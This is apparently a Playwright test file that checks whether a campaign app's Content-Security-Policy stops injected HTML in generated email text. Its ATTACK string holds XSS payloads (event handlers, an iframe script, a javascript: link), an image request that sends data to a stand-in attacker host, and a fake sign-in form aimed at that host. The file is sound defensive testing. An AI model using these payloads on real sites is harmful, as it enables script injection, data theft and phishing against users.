import { type APIResponse, type Page, expect } from "@playwright/test";
import type { Campaign, Content } from "../src/api/client";
import { KEY, type Server, test } from "./server";

/** What a hole in the rendering of a text could let through. */
const ATTACK = `
  <h1>A text</h1>
  <img src="data:," onerror="window.attacked = true">
  <svg onload="window.attacked = true"></svg>
  <iframe srcdoc="<script>parent.attacked = true</script>"></iframe>
  <style>h1 { color: rgb(1, 2, 3) }</style>
  <img src="https://attacker.example/?stolen">
  <a href="javascript:window.attacked = true">Read more</a>
  <form action="https://attacker.example/"><button>Sign in again</button></form>`;

const json = async <T>(answer: Promise<APIResponse>) => (await (await answer).json()) as T;

/** A campaign with a generated email, made without the app. */
async function campaign(page: Page, server: Server): Promise<string> {
  const headers = { "X-API-Key": KEY };
  const brief = {
    product_name: "EcoSip",
    product_description: "A steel bottle",
    target_audience: "Commuters",
    goal: "Orders",
    tone: "Plain",
    channels: ["email"],
  };
  const url = `${server.url}/api/v2/campaigns`;
  const data = { name: "Summer", workflow: "email-sequence", brief };
  const { id } = await json<Campaign>(page.request.post(url, { headers, data }));
  await page.request.post(`${url}/${id}/generate`, { headers, data: { revision: 1 } });
  let copy = "";
  await expect(async () => {
    const { content, run } = await json<Campaign>(page.request.get(`${url}/${id}`, { headers }));
    copy = content.find((item) => item.name === "copy")?.id ?? "";
    expect(copy !== "" && run?.running === false).toBe(true);
  }).toPass();
  await page.request.post(`${server.url}/api/v2/session`, { headers });
  return `/campaigns/${id}/content/${copy}`;
}

/** Opens the text with the attack in it, and returns the addresses that got a request. */
async function open(page: Page, address: string, policy: boolean): Promise<string[]> {
  const asked: string[] = [];
  await page.route("https://attacker.example/**", async (route) => {
    asked.push(route.request().url());
    await route.abort();
  });
  await page.route("**/content/*?version=*", async (route) => {
    const response = await route.fetch();
    const content = (await response.json()) as Content;
    await route.fulfill({ response, json: { ...content, html: ATTACK } });
  });
  if (!policy) {
    await page.route(`**${address}`, async (route) => {
      const response = await route.fetch();
      const headers = Object.entries(response.headers());
      const others = headers.filter(([name]) => name !== "content-security-policy");
      await route.fulfill({ response, headers: Object.fromEntries(others) });
    });
  }
  await page.goto(address);
  await expect(page.getByRole("heading", { name: "A text" })).toBeVisible();
  return asked;
}

const attacked = (page: Page) => page.evaluate(() => "attacked" in window);
const color = (page: Page) =>
  page.getByRole("heading", { name: "A text" }).evaluate((e) => getComputedStyle(e).color);

test("a script in a text does not run, even if the server let it through", async ({
  page,
  server,
  blocked,
}) => {
  const asked = await open(page, await campaign(page, server), true);
  await page.getByRole("link", { name: "Read more" }).click();
  // One each for the two handlers, the frame, the style, the picture and the link.
  await expect.poll(() => blocked.length).toBe(6);
  expect(await attacked(page)).toBe(false);
  expect(await color(page)).not.toBe("rgb(1, 2, 3)");
  // Not click(): it would wait for the page that the form asks for.
  await page.getByRole("button", { name: "Sign in again" }).dispatchEvent("click");
  await expect.poll(() => blocked.length).toBe(7);
  blocked.length = 0;
  expect(asked).toEqual([]);
});

test("without the policy the same text would run its script", async ({ page, server }) => {
  const asked = await open(page, await campaign(page, server), false);
  await expect.poll(() => attacked(page)).toBe(true);
  await expect.poll(() => asked).toEqual(["https://attacker.example/?stolen"]);
  expect(await color(page)).toBe("rgb(1, 2, 3)");
});
